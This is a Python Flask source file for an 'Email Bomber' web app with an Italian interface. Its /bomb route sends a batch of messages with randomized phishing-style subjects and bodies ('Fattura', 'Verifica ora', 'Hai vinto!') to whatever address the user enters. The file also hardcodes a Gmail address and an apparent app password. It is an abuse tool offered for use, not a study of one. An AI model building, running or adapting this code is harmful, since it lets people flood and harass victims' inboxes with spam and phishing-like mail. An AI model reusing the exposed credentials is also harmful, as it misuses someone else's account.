from flask import Flask, jsonify, request
import os
import random
import base64
import json
import urllib.request

app = Flask(__name__)

MY_EMAIL = 'jjbbbvc567@gmail.com'
MY_PASSWORD = 'zpkevvprppdzouyn'

def create_raw(to_email, subject, body):
    msg = f"From: {MY_EMAIL}\nTo: {to_email}\nSubject: {subject}\nContent-Type: text/plain; charset=UTF-8\n\n{body}"
    encoded = base64.urlsafe_b64encode(msg.encode()).decode()
    return encoded

def send_email(to_email, subject, body):
    try:
        raw = create_raw(to_email, subject, body)
        url = 'https://gmail.googleapis.com/gmail/v1/users/me/messages/send'
        data = json.dumps({"raw": raw}).encode()
        req = urllib.request.Request(url, data=data)
        req.add_header('Content-Type', 'application/json')
        req.add_header('Authorization', 'Basic ' + base64.b64encode(f"{MY_EMAIL}:{MY_PASSWORD}".encode()).decode())
        response = urllib.request.urlopen(req, timeout=10)
        result = response.read().decode()
        return {"ok": True, "detail": result}
    except Exception as e:
        return {"ok": False, "error": str(e)}

@app.route('/')
def home():
    return '''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Email Bomber</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,sans-serif;background:#0f0f23;color:#fff;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.container{background:#1a1a3e;border-radius:20px;padding:30px;width:100%;max-width:400px;text-align:center}
h1{font-size:28px;margin-bottom:20px}
input{width:100%;padding:15px;border-radius:10px;border:2px solid #333;background:#0f0f23;color:#fff;font-size:16px;margin-bottom:15px}
.btn{width:100%;padding:15px;border-radius:10px;border:none;font-size:18px;font-weight:bold;cursor:pointer;margin-bottom:10px}
.test{background:#4CAF50;color:#fff}
.bomb{background:#ff4444;color:#fff}
.result{margin-top:15px;padding:15px;border-radius:10px;background:#0f0f23;word-wrap:break-word;font-size:14px;text-align:left}
</style>
</head>
<body>
<div class="container">
<h1>💣 EMAIL BOMBER</h1>
<input type="email" id="email" placeholder="Email persona">
<button class="btn test" onclick="test()">📧 TEST</button>
<button class="btn bomb" onclick="bomb()">💣 BOMBARDA</button>
<div class="result" id="result">Pronto</div>
</div>
<script>
function test(){
document.getElementById('result').innerHTML='Invio...';
var email=document.getElementById('email').value;
fetch('/send?to='+encodeURIComponent(email)).then(function(r){return r.text()}).then(function(d){document.getElementById('result').innerHTML=d});
}
function bomb(){
document.getElementById('result').innerHTML='Bombardamento...';
var email=document.getElementById('email').value;
fetch('/bomb?to='+encodeURIComponent(email)).then(function(r){return r.text()}).then(function(d){document.getElementById('result').innerHTML=d});
}
</script>
</body>
</html>'''

@app.route('/send')
def send():
    to_email = request.args.get('to', MY_EMAIL)
    result = send_email(to_email, 'Test Email Bomber', 'Ciao! Il bombed funziona!')
    return json.dumps(result)

@app.route('/bomb')
def bomb():
    to_email = request.args.get('to', MY_EMAIL)
    subjects = ['Offerta!', 'Fattura', 'Ordine', 'Account', 'Premio', 'Newsletter', 'Avviso', 'Conferma']
    bodies = ['Clicca qui!', 'Allegato incluso', 'Confermato', 'Verifica ora', 'Hai vinto!', 'Novità', 'Importante', 'Dettagli ordine']
    count = 10
    results = []
    for i in range(count):
        s = random.choice(subjects)
        b = random.choice(bodies)
        r = send_email(to_email, s, b)
        results.append(r)
    success = sum(1 for r in results if r.get('ok'))
    return json.dumps({"ok": True, "sent": success, "total": count, "details": results[:3]})

@app.route('/debug')
def debug():
    result = send_email(MY_EMAIL, 'Debug Test', 'Se leggi questo Gmail funziona!')
    return json.dumps(result)

port = int(os.environ.get('PORT', 10000))
app.run(host='0.0.0.0', port=port)